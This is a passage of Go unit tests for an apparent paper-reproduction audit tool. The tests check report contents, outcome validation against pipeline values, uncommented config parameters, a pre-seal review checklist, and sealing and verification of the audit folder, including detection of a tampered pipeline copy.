		"no summary":     {cut(`<aside id="b-summary">`, `</aside>`), "no summary"},
		"no own section": {cut(`<section id="s-claim-1">`, `</section>`), `claim-1 (consistent): its finding links to the section "claim-1"`},
		// The scorecard is current, the findings were drawn before the last score.
		"old findings": {func(page string) string {
			at := strings.Index(page, `<section id="s-audit-findings">`)
			mark := at + strings.Index(page[at:], "<code>") + len("<code>")
			return page[:mark] + "000000000000" + page[mark+12:]
		}, `"What differs from the paper" is missing or older`},
	} {
		if problems := finalAfter(t, test.change); !strings.Contains(problems, test.want) {
			t.Errorf("%s: missing %q in\n%s", name, test.want, problems)
		}
	}
}

func TestFinalNeedsSkippedResultsAndTheComparisonInTheReport(t *testing.T) {
	dir, work := finished(t)
	edit(t, filepath.Join(dir, "targets.yaml"), "- id: claim-1", "- {id: fig3, kind: figure, where: Fig. 3, statement: a model, "+
		"importance: supporting, outcome: skipped, limited_by: choice, review: agreed}\n- id: claim-1")
	edit(t, filepath.Join(dir, "paper.yaml"), "independence: {earlier: []}", "independence: {earlier: [], compared: '2026-11-25T10:00:00Z'}")
	if _, _, err := Score(dir); err != nil {
		t.Fatal(err)
	}
	raw, _ := os.ReadFile(filepath.Join(dir, AuditFile))
	report := filepath.Join(work, "report.html")
	// fig3 is in the plan and the scorecard's counts only: the auditor's own text never names it.
	page := strings.Replace(reportFor(Mark(raw)), `<div id="b-audit-plan">`, `<div id="b-audit-plan">fig3`, 1)
	os.WriteFile(report, []byte(page), 0o644)
	printed(t, report)
	facts, _ := Load(dir)
	problems := strings.Join(FinalProblems(dir, facts), "\n")
	for _, want := range []string{"fig3 (skipped) is not in the report", `"Other audits of this paper" is missing or older`} {
		if !strings.Contains(problems, want) {
			t.Errorf("missing %q in\n%s", want, problems)
		}
	}
	page = strings.Replace(page, "</body>", `<section id="s-not-attempted">fig3: left out, agreed.</section>`+
		`<section id="s-audit-consistency">No other audits. sha256 `+Mark(raw)+`</section></body>`, 1)
	os.WriteFile(report, []byte(page), 0o644)
	reviewed(t, dir)
	if problems := FinalProblems(dir, facts); len(problems) > 0 {
		t.Errorf("named and compared, still: %v", problems)
	}
}

func TestFinalChecksThePackedPipelineAgainstTheFacts(t *testing.T) {
	dir, work := finished(t)
	facts, _ := Load(dir)
	archive := filepath.Join(work, "atlas.tar.gz")
	files := atlasPipeline(work)
	files["atlas/workflow/config.yaml"] = "n_top_genes: 2000  # assumption A1\nresolution: 0.8\n"
	files["atlas/expected/checksums.tsv"] = strings.Replace(files["atlas/expected/checksums.tsv"], "table1/counts.tsv", "table1/summary.tsv", 1)
	writeArchive(t, archive, files)
	problems := strings.Join(FinalProblems(dir, facts), "\n")
	for _, want := range []string{
		"workflow/config.yaml in the pipeline: no comment on resolution (line 2): say where each parameter comes from",
		"table1: evidence.path results/table1/counts.tsv is not a result of the packed pipeline",
	} {
		if !strings.Contains(problems, want) {
			t.Errorf("missing %q in\n%s", want, problems)
		}
	}
	if strings.Contains(problems, "fig1b") || strings.Contains(problems, "n_top_genes") {
		t.Errorf("a sourced parameter or a packed result is refused:\n%s", problems)
	}
}

func TestUncommentedParametersReadsConfigAsWritten(t *testing.T) {
	config := `# Methods, "Clustering": both from the paper
resolution: 0.8
n_neighbors: 15

n_pcs: 50
seeds:  # one per random step, see README
  umap: 0
  leiden: 1
markers:
  - CD8A
  - "CD8B # not a comment"
filter:
  min_genes: 200   # authors' code, qc.py line 12
  max_mito: 0.2
note: |
  free text: not a parameter
  second: line
# assumption A2
genes: [CD3E,
  CD4]
sheet: annotations.tsv

url: http://example.org/a#b
`
	got := strings.Join(UncommentedParameters([]byte(config)), "; ")
	want := "n_pcs (line 5); markers (line 10); markers (line 11); max_mito (line 14); note (line 15); url (line 23)"
	if got != want {
		t.Errorf("got  %s\nwant %s", got, want)
	}
	if bare := UncommentedParameters(nil); bare != nil {
		t.Errorf("no config: %v", bare)
	}
}

func TestValidateQuestionsOutcomesTheFactsDoNotSupport(t *testing.T) {
	dir := copyDir(t, "testdata/good")
	targets, paper := filepath.Join(dir, "targets.yaml"), filepath.Join(dir, "paper.yaml")
	edit(t, targets, "evidence: {path: results/fig1b/clusters.tsv, values: {clusters: 8}}", "evidence: {path: results/fig1b/clusters.tsv, values: {clusters: 9}}")
	edit(t, targets, "reported: {total: 2700}", "reported: {total: 2700, clusters: 8}")
	edit(t, targets, "tolerance: {relative: 0.05}", "tolerance: {relative: 0.02}")
	edit(t, paper, "depth: {level: processed,", "depth: {level: full,")
	edit(t, paper, "alternatives_tried: [1000, 3000], ", "")
	edit(t, paper, "  - {kind: revision,", "  - {kind: other,")
	edit(t, paper, "  - {kind: dissent,", "  - {kind: other,")
	edit(t, paper, "impact: minor}\n", "impact: minor}\n  - {id: A2, what: log-normalisation, why: not stated, impact: unknown}\n")
	facts, err := Load(dir)
	if err != nil {
		t.Fatal(err)
	}
	working, final := Validate(facts, false), Validate(facts, true)
	warnings := strings.Join(final.Warnings, "\n")
	for _, want := range []string{
		"fig1b: outcome exact, but clusters is 9 against the reported 8",
		"table1: outcome close, but total is 2638 against the reported 2700, outside the declared tolerance",
		"table1: evidence.values has no clusters",
		"assumption A2: no target relies on it",
		"interventions lists 0 of kind revision, but 1 outcome(s) are revised",
		"interventions lists 0 of kind dissent, but 1 outcome(s) are dissent",
	} {
		if !strings.Contains(warnings, want) {
			t.Errorf("missing warning %q in\n%s", want, warnings)
		}
	}
	for _, want := range []string{
		"depth.level is full, but no result was audited from there",
		"assumptions[0] (A1): impact minor comes from a rerun with alternatives",
	} {
		if !strings.Contains(strings.Join(final.Errors, "\n"), want) {
			t.Errorf("--final accepts: %q\n%s", want, strings.Join(final.Errors, "\n"))
		}
		if !strings.Contains(strings.Join(working.Warnings, "\n"), want) || len(working.Errors) > 0 {
			t.Errorf("while working it is a warning: %q\n%v\n%v", want, working.Warnings, working.Errors)
		}
	}
	// 1.84 is 1.8 at the precision the paper reports; a threshold written as text is not compared.
	for have, exact := range map[float64]bool{1.84: true, 1.86: false, 1.8: true} {
		if equalAtPrecision(1.8, have) != exact {
			t.Errorf("1.8 against %v: exact %v", have, !exact)
		}
	}
}

func TestSealNeedsTheReviewBeforeItRecordedForTheAuditAsItIs(t *testing.T) {
	dir, work := finished(t)
	path := filepath.Join(dir, ReviewFile)
	final := func() string {
		facts, err := Load(dir)
		if err != nil {
			t.Fatal(err)
		}
		return strings.Join(FinalProblems(dir, facts), "\n")
	}
	if problems := final(); problems != "" {
		t.Fatalf("a reviewed audit has problems:\n%s", problems)
	}

	// Not reviewed: nothing seals, and the first run writes the checklist with what each item asks.
	os.Remove(path)
	if problems := final(); !strings.Contains(problems, "pre-seal.yaml is missing: the audit was not reviewed before sealing") {
		t.Errorf("an audit without a review passes:\n%s", problems)
	}
	if _, _, err := Seal(dir, SealOptions{Out: filepath.Join(work, "out"), Now: time.Unix(0, 0)}); err == nil {
		t.Error("sealed without a review")
	}
	started, err := Review(dir, time.Unix(0, 0))
	if err != nil || !started.Started || started.Items != 23 {
		t.Fatalf("started %+v: %v", started, err)
	}
	checklist, _ := os.ReadFile(path)
	for _, want := range []string{"reviewed: null", "  summary-matches:\n    # The summary says what the scorecard and the findings say", "    status:\n"} {
		if !strings.Contains(string(checklist), want) {
			t.Errorf("the checklist lacks %q:\n%s", want, checklist)
		}
	}

	// Answers: every item needs one; fixed and n/a say what or why.
	result, _ := Review(dir, time.Unix(0, 0))
	if result.Recorded || !strings.Contains(strings.Join(result.Problems, "\n"), "23 of 23 items have no status yet: reported-as-printed, ") {
		t.Errorf("recorded with nothing answered: %+v", result)
	}
	answered := strings.ReplaceAll(string(checklist), "    status:\n", "    status: ok\n")
	// `rerun-command: ok` is short for its status; an id the checklist does not have is refused.
	answered = regexp.MustCompile(`(?s)  rerun-command:\n.*?note: ""\n`).ReplaceAllString(answered, "  rerun-command: ok\n  made-up: ok\n")
	answered = strings.Replace(answered, "fair-wording:\n    # Findings and sections describe what differs and what was missing, never intent.\n    status: ok",
		"fair-wording:\n    status: fixed", 1)
	answered = strings.Replace(answered, "user-knows-public:\n    # The user knows that the folder, this chat's transcript and the plan with their comments will be public.\n    status: ok",
		"user-knows-public:\n    status: later", 1)
	if answered == string(checklist) || strings.Count(answered, "status: ok") != 20 {
		t.Fatalf("the answers were not written:\n%s", answered)
	}
	os.WriteFile(path, []byte(answered), 0o644)
	result, _ = Review(dir, time.Unix(0, 0))
	problems := strings.Join(result.Problems, "\n")
	for _, want := range []string{"fair-wording: fixed needs a note: what you fixed", "user-knows-public: status must be one of ok, fixed, n/a",
		"made-up is not an item of the checklist"} {
		if !strings.Contains(problems, want) {
			t.Errorf("missing %q in\n%s", want, problems)
		}
	}
	if !strings.Contains(final(), "fair-wording: fixed needs a note") {
		t.Errorf("--final accepts unusable answers:\n%s", final())
	}
	rewritten, _ := os.ReadFile(path)
	fixed := strings.Replace(string(rewritten), "    status: fixed\n    note: \"\"", "    status: fixed\n    note: \"claim-1's section said the authors hid the test; now: the paper does not name it\"", 1)
	fixed = strings.Replace(fixed, "status: later\n    note: \"\"", "status: n/a\n    note: no user in this run", 1)
	os.WriteFile(path, []byte(fixed), 0o644)
	if problems := final(); !strings.Contains(problems, "every item has a status, but the review is not recorded") {
		t.Errorf("answered but not recorded passes:\n%s", problems)
	}
	if result, err := Review(dir, time.Unix(60, 0)); err != nil || !result.Recorded {
		t.Fatalf("not recorded: %v %+v", err, result)
	}
	if problems := final(); problems != "" {
		t.Fatalf("a recorded review has problems:\n%s", problems)
	}

	// The sealed folder keeps the answers.
	folder, _, err := Seal(dir, SealOptions{Out: filepath.Join(work, "out"), Now: time.Unix(120, 0)})
	if err != nil {
		t.Fatal(err)
	}
	session := readJSON(t, filepath.Join(folder, "provenance", "session.json"))
	kept := mapOf(session["pre_seal_review"])
	if mapOf(mapOf(kept["items"])["fair-wording"])["status"] != "fixed" || !strings.Contains(str(mapOf(mapOf(kept["items"])["fair-wording"])["note"]), "the paper does not name it") ||
		mapOf(kept["reviewed"])["at"] != "1970-01-01T00:01:00Z" || len(mapOf(kept["items"])) != 23 {
		t.Errorf("session.json does not keep the review: %v", kept)
	}

	// A report changed after the review: reviewed again, or not sealed.
	report := filepath.Join(work, "report.html")
	edit(t, report, "Both key results reproduced.", "Everything reproduced perfectly.")
	if problems := final(); !strings.Contains(problems, "the report changed since the review") || strings.Contains(problems, "audit.json changed") {
		t.Errorf("a report changed after the review passes:\n%s", problems)
	}
	// The review is of a finished audit: it is not recorded while something else stops the seal.
	edit(t, report, "cf-pill-final", "cf-pill-draft")
	result, _ = Review(dir, time.Unix(180, 0))
	if result.Recorded || !strings.Contains(strings.Join(result.Problems, "\n"), "the report is still a draft") {
		t.Errorf("recorded for a draft: %+v", result)
	}
	if data, _ := os.ReadFile(path); !strings.Contains(string(data), "reviewed: null") {
		t.Errorf("the record of the earlier review stays:\n%s", data)
	}
}

func TestTheChecklistIsTheSkills(t *testing.T) {
	skill, err := os.ReadFile("skill/references/pre-seal.md")
	if err != nil {
		t.Fatal(err)
	}
	var documented, recorded []string
	for _, line := range strings.Split(string(skill), "\n") {
		if rest, ok := strings.CutPrefix(line, "- [ ] `"); ok {
			id, _, _ := strings.Cut(rest, "`")
			documented = append(documented, id)
		}
	}
	for _, group := range ReviewChecklist {
		if !strings.Contains(string(skill), "### "+group.Title+"\n") {
			t.Errorf("pre-seal.md has no part %q", group.Title)
		}
		for _, item := range group.Items {
			recorded = append(recorded, item.ID)
		}
	}
	if strings.Join(documented, " ") != strings.Join(recorded, " ") {
		t.Errorf("the skill's checklist and ReviewChecklist differ:\nskill %v\ncode  %v", documented, recorded)
	}
}

func TestValuesComeFromThePipeline(t *testing.T) {
	dir, work := finished(t)
	// Left out of targets.yaml, they are read from results/<id>/values.json, with the path.
	edit(t, filepath.Join(dir, "targets.yaml"), "evidence: {values: {p: 0.03}}", "evidence: {report: claim-1}")
	facts, err := Load(dir)
	if err != nil {
		t.Fatal(err)
	}
	for _, item := range facts.Targets {
		target := mapOf(item)
		if target["id"] == "claim-1" {
			evidence := mapOf(target["evidence"])
			if mapOf(evidence["values"])["p"] != 0.03 || evidence["path"] != "results/claim-1/values.json" {
				t.Errorf("claim-1 evidence %v", evidence)
			}
		}
	}
	if problems := Validate(facts, true).Errors; len(problems) > 0 {
		t.Errorf("values read from the pipeline are refused: %v", problems)
	}

	// Typed by hand and different: an error, before scoring too.
	edit(t, filepath.Join(dir, "targets.yaml"), "values: {total: 2638}", "values: {total: 2700}")
	facts, _ = Load(dir)
	if problems := strings.Join(Validate(facts, false).Errors, "\n"); !strings.Contains(problems,
		"table1: evidence.values are not what the pipeline wrote in "+filepath.Join(work, "atlas", "results", "table1", "values.json")) {
		t.Errorf("typed values that differ are accepted:\n%s", problems)
	}
	edit(t, filepath.Join(dir, "targets.yaml"), "values: {total: 2700}", "values: {total: 2638}")

	// The pipeline ran again since it was packed: the archive's copy is not what the audit says.
	os.WriteFile(filepath.Join(work, "atlas", "results", "fig1b", "values.json"), []byte(`{"clusters": 9}`), 0o644)
	facts, _ = Load(dir)
	problems := strings.Join(PipelineProblems(str(facts.Paper["archive"]), facts), "\n")
	if !strings.Contains(problems, "fig1b: evidence.values are not the values the pipeline in the archive") {
		t.Errorf("stale values are accepted:\n%s", problems)
	}
	os.WriteFile(filepath.Join(work, "atlas", "results", "fig1b", "values.json"), []byte(atlasValues["fig1b"]), 0o644)

	// A pipeline that does not write a target's values, or was frozen without keeping a copy.
	files := atlasPipeline(work)
	delete(files, "atlas/"+referenceValues("table1"))
	delete(files, "atlas/"+referenceValues("fig1b"))
	files["atlas/expected/checksums.tsv"] = strings.Replace(files["atlas/expected/checksums.tsv"], ValuesPath("fig1b"), "results/fig1b/other.json", 1)
	archive := filepath.Join(work, "atlas.tar.gz")
	writeArchive(t, archive, files)
	facts, _ = Load(dir)
	problems = strings.Join(PipelineProblems(archive, facts), "\n")
	for _, want := range []string{
		"fig1b: the pipeline in the archive " + archive + " does not write results/fig1b/values.json: add a step that writes " +
			"what it reproduced there, under the names of reported (clusters)",
		"table1: the pipeline in the archive " + archive + " has no reference copy of results/table1/values.json",
	} {
		if !strings.Contains(problems, want) {
			t.Errorf("missing %q in\n%s", want, problems)
		}
	}
}

func TestSealedReadmeSaysHowToRerunAndVerifyChecksThePipeline(t *testing.T) {
	dir, work := finished(t)
	socket, _ := fakeBridge(t, []map[string]any{{"t": "1", "role": "agent", "text": "table1 revised; claim-1 dissent."}})
	transcript, err := Transcript(socket, "", "")
	if err != nil {
		t.Fatal(err)
	}
	folder, seal, err := Seal(dir, SealOptions{Out: filepath.Join(work, "out"), Transcript: transcript, Now: time.Unix(0, 0)})
	if err != nil {
		if problems, ok := err.(*ProblemsError); ok {
			t.Fatal(problems.Problems)
		}
		t.Fatal(err)
	}
	if seal["seal"] != SealVersion || SealVersion != 3 {
		t.Errorf("seal %v", seal["seal"])
	}
	readme, _ := os.ReadFile(filepath.Join(folder, "README.md"))
	for _, want := range []string{
		"## How to rerun",
		"codeflower reproduce pipeline.tar.gz --data FOLDER --output rerun",
		"(`ghcr.io/example/sandbox:1@sha256:feed`)",
		"The audit's run took 5 min on 4 cores, with up to 2100 MB of memory.",
		"| `data/raw/counts.h5ad` | downloaded by `codeflower reproduce` from https://zenodo.org/records/1/files/counts.h5ad | 3.0 MB |",
		"| `data/raw/table_s1.csv` | **by hand**: Open \"Supplementary\" on the page, download Table S1 (https://journal.example.org/article/1) | 2 kB |",
		"give it with `--data FOLDER`",
		"`uv pip install --require-hashes --no-deps -r env/requirements.lock`",
		"`OMP_NUM_THREADS=1`",
		"The audit ran on linux/amd64",
		"| table1 | close | processed, limited by resources | workstation (measured) |",
	} {
		if !strings.Contains(string(readme), want) {
			t.Errorf("README lacks %q:\n%s", want, readme)
		}
	}
	if problems := Verify(folder); len(problems) > 0 {
		t.Fatal(problems)
	}

	// pipeline/ edited, every hash recomputed: it is no longer the archive, nor what the audit says.
	forged := filepath.Join(t.TempDir(), "forged")
	os.Rename(copyDir(t, folder), forged)
	os.WriteFile(filepath.Join(forged, "pipeline", filepath.FromSlash(referenceValues("fig1b"))), []byte(`{"clusters": 7}`), 0o644)
	os.WriteFile(filepath.Join(forged, "pipeline", "workflow", "extra.smk"), []byte("rule x:\n"), 0o644)
	reseal(t, forged)
	problems := strings.Join(Verify(forged), "\n")
	for _, want := range []string{
		"pipeline/expected/reference/results/fig1b/values.json: differs from pipeline.tar.gz",
		"pipeline/workflow/extra.smk: not in pipeline.tar.gz",
		"fig1b: evidence.values are not the values the pipeline in pipeline/ wrote in results/fig1b/values.json",
	} {
		if !strings.Contains(problems, want) {
			t.Errorf("missing %q in\n%s", want, problems)
		}
	}

	// A seal 2 folder, from before, verifies without these checks.
	second := filepath.Join(t.TempDir(), "seal-2")
	os.Rename(copyDir(t, forged), second)
	sealJSON := readJSON(t, filepath.Join(second, "SEAL.json"))
	sealJSON["seal"] = 2
	data, _ := Canonical(sealJSON)
	os.WriteFile(filepath.Join(second, "SEAL.json"), data, 0o644)
	if problems := Verify(second); len(problems) > 0 {
		t.Errorf("a seal 2 folder fails: %v", problems)
	}
}

func TestSessionIDFromTheAgentsVariables(t *testing.T) {
	env := map[string]string{"ANTIGRAVITY_CONVERSATION_ID": "a1"}
	if got := SessionID(func(name string) string { return env[name] }); got != "a1" {
		t.Fatalf("SessionID = %q, want a1", got)
	}
	env["CLAUDE_CODE_SESSION_ID"] = "c1"
	if got := SessionID(func(name string) string { return env[name] }); got != "c1" {
		t.Fatalf("SessionID = %q, want c1 first", got)
	}
	if got := SessionID(func(string) string { return "" }); got != "" {
		t.Fatalf("SessionID = %q outside a chat", got)
	}
}
